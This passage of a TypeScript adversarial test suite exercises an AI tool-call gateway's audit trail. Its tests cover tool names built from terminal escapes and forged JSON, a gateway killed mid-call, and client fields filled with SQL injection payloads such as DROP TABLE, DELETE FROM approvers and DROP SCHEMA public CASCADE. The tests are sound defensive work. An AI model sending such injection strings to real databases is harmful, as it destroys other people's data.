      events.length === 4 && events.filter((event) => event.tool === name).length === 2,
      "the trail does not hold the name as it was sent, in the decision and in the completion",
    );
    const tail = await database.command(["audit", "tail", "-n", "100"]);
    found.expect(
      tail.code === 0 &&
        lines(tail.stdout).length === events.length &&
        !/[\p{Cc}\p{Cf}\p{Zl}\p{Zp}]/u.test(tail.stdout.replaceAll("\n", "")),
      "audit tail did not print one line per event, free of control and direction characters",
    );
    const jsonl = await database.command(["audit", "export", "--format", "jsonl"]);
    const records = lines(jsonl.stdout).map(parsed).map(asRecord);
    found.expect(
      jsonl.code === 0 &&
        records.length === events.length &&
        records.filter((record) => record?.["tool"] === name).length === 2,
      "the JSON-lines export does not hold one line per event with the name intact",
    );
    const csv = await database.command(["audit", "export", "--format", "csv"]);
    const table = parseCsv(csv.stdout);
    const column = table?.[0]?.indexOf("tool") ?? -1;
    found.expect(
      csv.code === 0 &&
        table?.length === events.length + 1 &&
        table.filter((row) => row[column] === name).length === 2,
      "the CSV export does not hold one record per event with the name intact",
    );
    const verified = await verify(database);
    found.expect(verified.code === 0, "the trail does not verify");
    const page = await auditPage(directory, database);
    found.expect(
      page.status === 200 &&
        page.body.includes("\\u001b[2J") &&
        !hasHiddenCharacter(page.body) &&
        ownMarkupOnly(page.body),
      "the audit page of the web interface does not show the name as text with its control and direction characters escaped",
    );
    return found.conclude(
      "A call to a tool whose name is 256 characters of terminal escapes, direction marks, " +
        "quotes, commas, line breaks, a NUL and half-forged JSON was denied by default and " +
        "recorded with the name as sent. `audit tail` printed one line per event with no " +
        "control or direction character in it; the JSON-lines and CSV exports have one record per event and give the name " +
        "back character for character; the audit page of the web interface shows it as text, " +
        "with every such character as a visible escape; the trail verifies.",
    );
  });

const FORWARDED_MARK = "the-upstream-has-the-call";

/** ATK-F-19: the gateway killed right after it forwarded a call. */
export const gatewayKilledAfterForwarding: Scenario = ({ directory }) =>
  withDatabase(directory, async (database) => {
    const fake = fakeUpstreamCommand({
      // The upstream says it has the call and never answers it.
      rules: [{ method: "tools/call", do: [{ type: "stderr", text: FORWARDED_MARK }] }],
    });
    const gatewayDirectory = join(directory, "gateway");
    mkdirSync(gatewayDirectory, { recursive: true });
    const configFile = join(gatewayDirectory, "chaperone.config.yaml");
    writeFileSync(
      configFile,
      JSON.stringify({
        version: 1,
        upstream: { name: "fake", command: fake.command, args: fake.args, env: fake.env },
        policy: { path: "policy.yaml" },
        actor: { id: "attacker" },
        store: { driver: "postgres", url: `\${${DATABASE_URL_ENV}}` },
      }),
    );
    writeFileSync(join(gatewayDirectory, "policy.yaml"), referencePolicy(ALLOWLIST));
    const child = spawn(process.execPath, [BIN, "run", "--config", configFile], {
      cwd: gatewayDirectory,
      env: {
        ...Object.fromEntries(
          Object.entries(process.env).filter(([name]) => !name.startsWith("CHAPERONE_")),
        ),
        [DATABASE_URL_ENV]: database.url,
      },
    });
    let stderr = "";
    const exit = { ended: false };
    child.stderr.on("data", (chunk: Buffer) => (stderr += chunk.toString("utf8")));
    child.stdout.resume();
    child.on("close", () => {
      exit.ended = true;
    });
    const upstreamPid = (): number | undefined => {
      for (const entry of stderr.split("\n")) {
        const record = asRecord(parsed(entry));
        if (record?.["msg"] === "gateway started" && typeof record["pid"] === "number") {
          return record["pid"];
        }
      }
      return undefined;
    };
    const alive = (pid: number): boolean => {
      try {
        process.kill(pid, 0);
        return true;
      } catch {
        return false;
      }
    };
    try {
      child.stdin.write(`${JSON.stringify(toolCall(1, ALLOWED_TOOL, { text: "run" }))}\n`);
      await until(
        () => stderr.includes(FORWARDED_MARK) || exit.ended,
        "the upstream to get the call",
      );
      if (exit.ended) {
        throw new Error("the gateway ended before it forwarded the call");
      }
      child.kill("SIGKILL");
      await until(() => exit.ended, "the gateway to die");
    } finally {
      child.kill("SIGKILL");
      const pid = upstreamPid();
      if (pid !== undefined && alive(pid)) {
        // Its input closed with the gateway; it is given no time to linger.
        try {
          process.kill(pid, "SIGKILL");
        } catch {
          // It ended in between.
        }
      }
    }
    const events = await database.events();
    const decisions = events.filter((event) => event.eventType === "call_decision");
    const found = findings();
    found.expect(
      decisions.length === 1 && decisions[0]?.decision === "allow" && decisions[0].callId !== null,
      "the trail does not hold the decision to forward the call",
    );
    found.expect(
      !events.some((event) => event.eventType === "call_completed"),
      "the trail says how a call ended that the gateway never saw end",
    );
    found.expect(
      !events.some((event) => event.eventType === "gateway_stop"),
      "the trail says the gateway stopped in order",
    );
    const verified = await verify(database);
    found.expect(verified.code === 0, "the trail does not verify");
    return found.conclude(
      "A gateway was killed (`SIGKILL`) once the upstream had the call it forwarded and before " +
        "any answer. The trail holds the `call_decision` of that call, written before it was " +
        "forwarded, with no `call_completed` and no `gateway_stop` after it: the unpaired " +
        "decision is the evidence that the call may have run. The trail verifies.",
    );
  });

/** ATK-F-20: SQL in every field a client fills. */
export const sqlInRecordedFields: Scenario = ({ directory }) =>
  withDatabase(directory, async (database) => {
    const drop = "'); DROP TABLE audit_events; DELETE FROM approvers; --";
    const dollar = "$$; DROP SCHEMA public CASCADE; $$ \\'; TRUNCATE approvals; /*";
    const sent = { [drop]: dollar, list: [drop, { [dollar]: drop }], text: `${drop}${dollar}` };
    const { result, events } = await recorded(directory, database, (gateway) =>
      gateway.send(toolCall(drop, drop, sent, clientMeta(drop, dollar))),
    );
    const found = findings();
    found.expect(result.exitCode === 0, "the gateway did not exit cleanly");
    const decision = events.find((event) => event.eventType === "call_decision");
    found.expect(events.length === 4, "the trail does not have its four events");
    found.expect(
      decision?.tool === drop &&
        decision.clientName === drop &&
        decision.clientVersion === dollar &&
        decision.requestId === `s:${drop}`,
      "a field of the event is not the text that was sent",
    );
    found.expect(
      ordered(decision?.argsRedacted) === ordered(sent),
      "the recorded arguments are not the ones that were sent",
    );
    for (const table of ["audit_events", "approvals", "approvers", "schema_migrations"]) {
      const count = await database.schema.admin.query(`SELECT count(*) FROM ${table}`).then(
        () => true,
        () => false,
      );
      found.expect(count, `the table ${table} is gone`);
    }
    const verified = await verify(database);
    found.expect(verified.code === 0, "the trail does not verify");
    return found.conclude(
      "A call carried statements that drop, delete and truncate, with quotes, dollar quotes, " +
        "comments and backslashes, as its tool name, request id, client name, client version " +
        "and argument keys and values. The event holds each of them as the text it is, the " +
        "four tables are there, and the trail verifies: every value reached the database as a " +
        "parameter.",
    );
  });
